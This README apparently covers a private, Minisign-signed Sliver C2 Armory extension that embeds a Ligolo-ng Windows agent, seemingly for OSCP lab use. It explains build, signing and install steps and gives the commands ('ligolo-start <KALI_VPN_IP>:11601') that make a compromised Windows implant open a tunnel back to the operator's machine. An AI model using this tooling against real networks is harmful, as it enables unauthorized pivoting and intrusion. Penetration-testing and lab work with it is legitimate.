# Private Ligolo Armory

This is a private, signed Sliver Armory catalog for the Windows x64 Ligolo agent. It installs through Sliver's `armory install`. The package and index are signed with Minisign. The signing key stays outside this workspace at `~/.config/oscp-ligolo-armory/minisign.key`.

## Install from the private GitHub release

The release contains a signed Armory index and extension package. Clone this private repository on Kali, sign in with GitHub CLI (`gh` or `gh.exe`), then run:

```sh
python3 configure_client.py
```

Restart the Sliver client. In its console:

```text
armory install ligolo-start --armory oscp-ligolo --force
```

`configure_client.py` pins this repository's public key and GitHub release URL, preserving other Armories. It installs a helper that reads your existing GitHub CLI login. Sliver's `armory add --authcmd` validates before it runs the helper, so direct first-time registration fails for a private repository. The setup command writes no token to disk, but later Sliver Armory changes may save the current authorization header in `~/.sliver-client/armories.json`; keep that file private. The signing key is never published.

Avoid `armory info` while authenticated: Sliver prints the current authorization header in its output.

## Build and serve locally

From this directory:

```sh
python3 build_armory.py --agent /path/to/windows/agent.exe
python3 -m http.server 18376 --bind 127.0.0.1 --directory dist
```

The build prints the public key. Keep the HTTP server running while installing or updating. The build embeds the supplied agent in `ligolo.dll` and writes the signed package and index to `dist/`. In the OSCP workspace, `--agent` may be omitted because it defaults to `tools/ligolo-ng-0.9.2/agent.exe`.

For a GitHub release, build with `--github-repo OWNER/REPO`, then upload `dist/armory.json`, `dist/armory.minisig`, `dist/ligolo-start.tar.gz`, and `dist/ligolo-start.minisig` as release assets. This puts the GitHub release URL in the signed index. The private signing key stays in `~/.config/oscp-ligolo-armory/minisign.key`.

## Install from the local catalog

```text
armory add oscp-ligolo --url http://127.0.0.1:18376/index.json --pubkey <PUBLIC_KEY>
armory install ligolo-start --armory oscp-ligolo
extensions
```

The catalog contains one package that provides `ligolo-start`, `ligolo-status`, and `ligolo-stop`. After selecting a Windows x64 session:

```text
use <SESSION_ID>
ligolo-start <KALI_VPN_IP>:11601
ligolo-status
ligolo-stop
```

The selected implant starts a separate Windows Ligolo agent process. Run the Ligolo proxy and manage tunnels from Kali. Rebuild and use `armory install ligolo-start --armory oscp-ligolo --force` to update the extension.
